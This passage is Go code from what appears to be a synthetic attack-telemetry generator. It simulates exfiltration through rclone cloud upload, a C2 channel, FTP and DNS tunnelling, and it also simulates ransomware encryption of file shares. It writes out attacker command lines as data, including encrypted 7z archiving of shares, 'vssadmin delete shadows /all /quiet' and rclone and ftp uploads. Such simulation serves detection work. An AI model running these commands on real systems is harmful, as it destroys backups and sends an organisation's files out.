	archive := `C:\ProgramData\` + strings.ToLower(dept[:2]) + g.alnum(5) + ".7z"
	zip := func(h *host, at time.Time) {
		p := w.newProc(`C:\Program Files\7-Zip\7z.exe`, fmt.Sprintf(`"C:\Program Files\7-Zip\7z.exe" a -mhe=on -p%s %s D:\Shares\%s\*`, g.alnum(10), archive, dept), acct)
		w.procCreate(h, at, p, shell)
		w.fileCreate(h, at.Add(g.dur(40*time.Second, 3*time.Minute)), p, archive)
	}
	switch in.exfil.id {
	case "cloud":
		in.exfilHost = last
		in.exfilDomain = w.takeDomain()
		in.exfilIP = w.takeIP()
		zip(last, t)
		tu := t.Add(g.dur(4*time.Minute, 8*time.Minute))
		rc := w.newProc(`C:\ProgramData\rclone.exe`, fmt.Sprintf(`C:\ProgramData\rclone.exe copy %s remote:%s --transfers 4 --no-check-certificate`, archive, g.alnum(8)), acct)
		w.procCreate(last, tu, rc, shell)
		in.exfilTool = tu
		in.exfilTime = tu.Add(g.dur(1*time.Second, 3*time.Second))
		w.dns(in.exfilTime.Add(-200*time.Millisecond), last.IP, in.exfilDomain, "A", in.exfilIP)
		for i := range g.between(3, 7) {
			ti := in.exfilTime.Add(time.Duration(i) * g.dur(15*time.Second, 90*time.Second))
			fl := w.newFlow(last.IP, in.exfilIP, 443)
			if i == 0 {
				w.netConnect(last, ti, rc, fl, in.exfilDomain)
			}
			w.tls(ti.Add(100*time.Millisecond), fl, in.exfilDomain)
			w.conn(ti, fl, "tcp", "ssl", "SF", g.between(80, 400)*1000000+g.intn(999999), g.between(40000, 200000), float64(g.between(200, 1200)))
		}
	case "c2":
		// The archive goes back to the first host, which sends it on
		// over the implant's own channel.
		in.exfilHost = in.p0
		in.exfilDomain = in.c2Domain
		in.exfilIP = in.c2IP
		zip(last, t)
		tc := t.Add(g.dur(4*time.Minute, 8*time.Minute))
		cp := w.newProc(pathCmd, fmt.Sprintf(`C:\Windows\system32\cmd.exe /c copy \\%s\C$\ProgramData\%s %s\`, last.Name, baseName(archive), dirName(in.implant)), implant.user)
		w.procCreate(in.p0, tc, cp, implant)
		fl := w.newFlow(in.p0.IP, last.IP, 445)
		w.conn(tc, fl, "tcp", "smb", "SF", g.between(20000, 90000), g.between(200, 900)*1000000, float64(g.between(30, 300)))
		in.exfilTime = tc.Add(g.dur(2*time.Minute, 5*time.Minute))
		for i := range g.between(3, 6) {
			ti := in.exfilTime.Add(time.Duration(i) * g.dur(40*time.Second, 2*time.Minute))
			w.c2Conn(ti, in.p0, g.between(60, 300)*1000000, g.between(20000, 90000), float64(g.between(100, 600)), false)
			in.c2conns++
		}
	case "ftp":
		in.exfilHost = last
		in.exfilIP = w.takeIP()
		zip(last, t)
		tf := t.Add(g.dur(4*time.Minute, 8*time.Minute))
		script := `C:\ProgramData\` + g.alnum(4) + ".txt"
		ftp := w.newProc(`C:\Windows\System32\ftp.exe`, fmt.Sprintf(`ftp.exe -i -s:%s %s`, script, in.exfilIP), acct)
		w.procCreate(last, tf, ftp, shell)
		in.exfilTool = tf
		in.exfilTime = tf.Add(g.dur(1*time.Second, 3*time.Second))
		ctl := w.newFlow(last.IP, in.exfilIP, 21)
		w.conn(in.exfilTime, ctl, "tcp", "ftp", "SF", g.between(400, 900), g.between(600, 1500), float64(g.between(200, 900)))
		data := w.newFlow(last.IP, in.exfilIP, 20000+g.intn(10000))
		w.conn(in.exfilTime.Add(2*time.Second), data, "tcp", "ftp-data", "SF", g.between(150, 900)*1000000, g.between(2000, 9000), float64(g.between(180, 880)))
	case "ransom":
		in.exfilHost = last
		in.ransomExt = pick(g, ransomExts)
		exe := `C:\ProgramData\` + g.alnum(6) + ".exe"
		w.fileCreate(last, t.Add(-time.Minute), shell, exe)
		in.exfilTime = t
		vss := w.newProc(`C:\Windows\System32\vssadmin.exe`, `vssadmin.exe delete shadows /all /quiet`, acct)
		vss.integrity = "High"
		w.procCreate(last, t, vss, shell)
		rw := w.newProc(exe, exe+" -path D:\\Shares", acct)
		rw.hashes = "SHA256=" + strings.ToUpper(g.hex(64))
		w.procCreate(last, t.Add(g.dur(30*time.Second, 90*time.Second)), rw, shell)
		n := g.between(40, 120)
		in.encrypted = n
		te := t.Add(2 * time.Minute)
		for i := range n {
			f := fmt.Sprintf(`D:\Shares\%s\%s-%s-%d.%s.%s`, pick(g, shareDirs), pick(g, docWords), pick(g, docWords), i, pick(g, []string{"docx", "xlsx", "pdf", "csv"}), in.ransomExt)
			w.fileCreate(last, te.Add(time.Duration(i)*g.dur(400*time.Millisecond, 3*time.Second)), rw, f)
		}
		w.fileCreate(last, te.Add(time.Duration(n)*3*time.Second+time.Second), rw, `D:\Shares\README_`+strings.ToUpper(in.ransomExt)+`.txt`)
	case "dns":
		in.exfilHost = last
		in.exfilDomain = w.takeDomain()
		zip(last, t)
		tt := t.Add(g.dur(4*time.Minute, 8*time.Minute))
		tool := `C:\ProgramData\` + strings.TrimSuffix(pick(g, implantNames), ".exe") + "x.exe"
		p := w.newProc(tool, fmt.Sprintf(`%s --dns domain=%s --file %s`, tool, in.exfilDomain, archive), acct)
		w.procCreate(last, tt, p, shell)
		in.exfilTool = tt
		in.exfilTime = tt.Add(g.dur(1*time.Second, 2*time.Second))
		// The tool first checks its domain answers, then sends the
		// archive in the names it looks up.
		w.dns(in.exfilTime, last.IP, in.exfilDomain, "TXT", g.alnum(24))
		n := g.between(60, 160)
		in.tunnelCount = n + 1
		for i := 1; i <= n; i++ {
			q := g.hex(48) + "." + g.hex(12) + "." + in.exfilDomain
			ans := g.alnum(40)
			w.dns(in.exfilTime.Add(time.Duration(i)*g.dur(1*time.Second, 6*time.Second)), last.IP, q, "TXT", ans)
		}
	}
}

func dirName(p string) string {
	if i := strings.LastIndexByte(p, '\\'); i >= 0 {
		return p[:i]
	}
	return p
}
